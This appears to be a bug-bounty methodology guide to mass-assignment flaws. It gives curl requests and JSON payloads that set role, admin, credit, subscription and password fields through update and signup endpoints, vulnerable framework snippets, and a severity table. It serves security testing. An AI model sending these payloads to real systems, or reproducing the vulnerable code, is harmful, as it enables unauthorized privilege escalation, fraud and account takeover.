# Hunt: Mass Assignment

## Overview

Mass assignment occurs when an application automatically binds HTTP request parameters to model/object properties without filtering. Attackers can set fields that should not be user-modifiable.

## Common Targets

| Field | Impact |
|-------|--------|
| `role` / `is_admin` / `admin` | Privilege escalation |
| `is_verified` / `email_verified` | Skip verification |
| `subscription` / `plan` / `tier` | Free premium access |
| `credits` / `balance` / `tokens` | Financial fraud |
| `password` | ATO (bypass current password requirement) |
| `stripe_customer_id` | Billing manipulation |
| `api_key` / `secret` | Secret exposure |
| `locked` / `active` | Account state manipulation |

## Methodology

### Step 1: Profile the Object

```bash
# GET the user object to see all existing fields
curl https://api.target.com/v1/user/me \
  -H "Authorization: Bearer TOKEN"

# Response reveals structure:
{
  "id": 123,
  "email": "user@target.com",
  "name": "John",
  "role": "user",
  "is_verified": true,
  "subscription": "free",
  "credits": 10
}
```

### Step 2: Guess Hidden Fields

Fields that may exist in DB but not in GET response:
```
is_admin, admin, superuser, role, group
is_verified, email_verified, phone_verified
subscription_tier, plan, subscription
credits, balance, points, tokens
stripe_id, payment_method_id
locked, suspended, active, disabled
permissions, scopes
```

### Step 3: Inject in Update Endpoint

```bash
# Test each field in PATCH/PUT/POST
curl -X PATCH https://api.target.com/v1/user/me \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "John",
    "role": "admin",
    "is_admin": true,
    "subscription": "enterprise",
    "credits": 999999,
    "is_verified": true
  }'

# Then GET user to see which fields changed
curl https://api.target.com/v1/user/me -H "Authorization: Bearer TOKEN"
```

## Framework-Specific Patterns

### Ruby on Rails

```ruby
# Vulnerable (pre-attr_accessible era or missing strong params):
User.update(params[:user])

# Strong params vulnerability — look for:
params.permit(:name, :email)
# If not filtering :role, inject role in request
```

### Django

```python
# Vulnerable ModelForm
class UserForm(ModelForm):
    class Meta:
        model = User
        fields = '__all__'  # ← mass assignment bug
```

### Laravel (PHP)

```php
// Vulnerable
User::create($request->all());

// Safe (but check if $fillable is complete)
protected $fillable = ['name', 'email'];
// Not in fillable but still might work via update()
```

### Spring Boot

```java
// Vulnerable
@PostMapping("/user")
public User update(@RequestBody User user) {
    return userRepository.save(user);
}
// user.setRole() can be set by attacker
```

## Registration Endpoint Mass Assignment

```bash
# During signup, try extra fields
POST /api/register
{
  "name": "John",
  "email": "john@example.com",
  "password": "Password123!",
  "role": "admin",
  "is_admin": true,
  "subscription": "enterprise"
}
```

## Password Field Mass Assignment

```bash
# PATCH profile without knowing current password
PATCH /api/user/me
{
  "name": "New Name",
  "password": "NewPass123!",
  "password_confirmation": "NewPass123!"
}
# If accepted without current_password → ATO risk
```

## Nested Object Mass Assignment

```bash
# Profile with nested objects
PATCH /api/user/me
{
  "profile": {
    "bio": "hacker",
    "settings": {
      "is_admin": true,
      "notification_level": "none"
    }
  },
  "billing": {
    "plan": "enterprise",
    "trial_end": "2099-12-31"
  }
}
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Mass assignment → `role: admin` → privesc | Critical |
| Mass assignment → `credits: 999999` → financial fraud | High-Critical |
| Mass assignment → free premium subscription | High |
| Mass assignment → skip email verification | Medium-High |
| Mass assignment → password change without auth | High-Critical |
| Mass assignment → `locked: false` → access suspended accounts | Medium |
